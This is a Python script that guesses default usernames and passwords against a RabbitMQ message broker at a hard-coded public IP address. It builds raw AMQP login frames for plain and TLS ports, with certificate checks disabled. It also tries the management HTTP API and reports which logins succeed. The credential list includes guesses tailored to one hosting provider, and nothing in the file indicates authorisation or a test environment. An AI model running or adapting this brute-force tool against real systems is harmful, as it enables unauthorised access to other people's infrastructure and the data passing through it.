#!/usr/bin/env python3
import base64
import json
import socket
import ssl
import struct
import urllib.error
import urllib.request

HOST = "188.225.85.94"
AMQP_HEADER = b"AMQP\x00\x00\x09\x01"
PAIRS = [
    ("guest", "guest"),
    ("guest", "password"),
    ("admin", "admin"),
    ("admin", "password"),
    ("admin", "rabbitmq"),
    ("admin", "changeme"),
    ("administrator", "administrator"),
    ("rabbitmq", "rabbitmq"),
    ("rabbitmq", "guest"),
    ("rabbitmq", "admin"),
    ("rabbitmq", "password"),
    ("rabbit", "rabbit"),
    ("user", "password"),
    ("root", "root"),
    ("root", "password"),
    ("timeweb", "timeweb"),
    ("timeweb", "password"),
    ("timeweb", "timeweb123"),
    ("timeweb", "TimeWeb123!"),
    ("timeweb-cloud", "timeweb-cloud"),
    ("test", "test"),
    ("monitoring", "monitoring"),
    ("monitoring", "password"),
    ("app", "app"),
    ("celery", "celery"),
    ("default", "default"),
    ("changeme", "changeme"),
    ("mq", "mq"),
    ("broker", "broker"),
    ("cloud", "cloud"),
]


def recv_exact(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise EOFError(f"EOF after {len(buf)}/{n} bytes")
        buf += chunk
    return buf


def read_frame(sock):
    hdr = recv_exact(sock, 7)
    ftype, channel, size = struct.unpack("!BHI", hdr)
    payload = recv_exact(sock, size)
    end = recv_exact(sock, 1)
    return ftype, channel, payload, end


def method_of(payload):
    if len(payload) < 4:
        return None
    return int.from_bytes(payload[0:2], "big"), int.from_bytes(payload[2:4], "big")


def attempt(port, user, password, timeout=4):
    raw = None
    try:
        raw = socket.create_connection((HOST, port), timeout=timeout)
        raw.settimeout(timeout)
        if port == 5671:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            raw = ctx.wrap_socket(raw)
        raw.sendall(AMQP_HEADER)
        ftype, channel, payload, end = read_frame(raw)
        if method_of(payload) != (10, 10):
            return {"status": "protocol_error", "detail": f"start={method_of(payload)}"}
        response = b"\x00" + user.encode() + b"\x00" + password.encode()
        fields = (
            b"\x00\x00\x00\x00"
            + b"\x05PLAIN"
            + struct.pack("!I", len(response)) + response
            + b"\x05en_US"
        )
        start_ok = b"\x00\x0a\x00\x0b" + fields
        raw.sendall(b"\x01\x00\x00" + struct.pack("!I", len(start_ok)) + start_ok + b"\xce")
        ftype, channel, payload, end = read_frame(raw)
        m = method_of(payload)
        if m == (10, 30):
            return {"status": "auth_success", "detail": "Connection.Tune"}
        if m == (10, 50):
            code = int.from_bytes(payload[4:6], "big") if len(payload) >= 6 else None
            tlen = payload[6] if len(payload) >= 7 else 0
            text = payload[7:7 + tlen].decode("utf-8", "replace") if len(payload) >= 7 + tlen else ""
            return {"status": "auth_failed", "code": code, "detail": text[:200]}
        return {"status": "unexpected", "detail": f"method={m}"}
    except Exception as e:
        return {"status": "error", "detail": f"{type(e).__name__}: {e}"[:240]}
    finally:
        try:
            if raw:
                raw.close()
        except Exception:
            pass


def mgmt_overview(user, password, timeout=4):
    ctx = ssl._create_unverified_context()
    auth = base64.b64encode(f"{user}:{password}".encode()).decode()
    req = urllib.request.Request(
        "https://188.225.85.94:15671/api/overview",
        headers={"Authorization": "Basic " + auth, "User-Agent": "p7-amqp-probe/1.0"},
    )
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as r:
            body = r.read(300).decode("utf-8", "replace")
            return {"status": r.status, "success": True, "body": body}
    except urllib.error.HTTPError as e:
        return {"status": e.code, "success": False}
    except Exception as e:
        return {"status": None, "success": False, "error": f"{type(e).__name__}: {e}"[:200]}


def main():
    summary = {"host": HOST, "tested_pairs": len(PAIRS), "amqp": {}, "management": {}}
    for port in (5672, 5671):
        results = []
        for user, password in PAIRS:
            r = attempt(port, user, password)
            results.append({"user": user, "status": r.get("status"), "code": r.get("code"), "detail": r.get("detail")})
            print("AMQP_RESULT", json.dumps({"port": port, "user": user, **r}, ensure_ascii=False), flush=True)
        summary["amqp"][str(port)] = results
        print("AMQP_PORT_SUMMARY", json.dumps({
            "port": port,
            "total": len(results),
            "success": sum(1 for x in results if x["status"] == "auth_success"),
            "auth_failed": sum(1 for x in results if x["status"] == "auth_failed"),
            "errors": sum(1 for x in results if x["status"] == "error"),
        }))
    for user, password in PAIRS:
        r = mgmt_overview(user, password)
        summary["management"][user] = r
        print("MGMT_RESULT", json.dumps({"user": user, **r}, ensure_ascii=False), flush=True)
    print("AMQP_SUMMARY", json.dumps({
        "port_5672_success": sum(1 for x in summary["amqp"]["5672"] if x["status"] == "auth_success"),
        "port_5671_success": sum(1 for x in summary["amqp"]["5671"] if x["status"] == "auth_success"),
        "management_success": sum(1 for v in summary["management"].values() if v.get("success")),
        "management_401": sum(1 for v in summary["management"].values() if v.get("status") == 401),
        "management_errors": sum(1 for v in summary["management"].values() if v.get("status") is None),
    }))


if __name__ == "__main__":
    main()
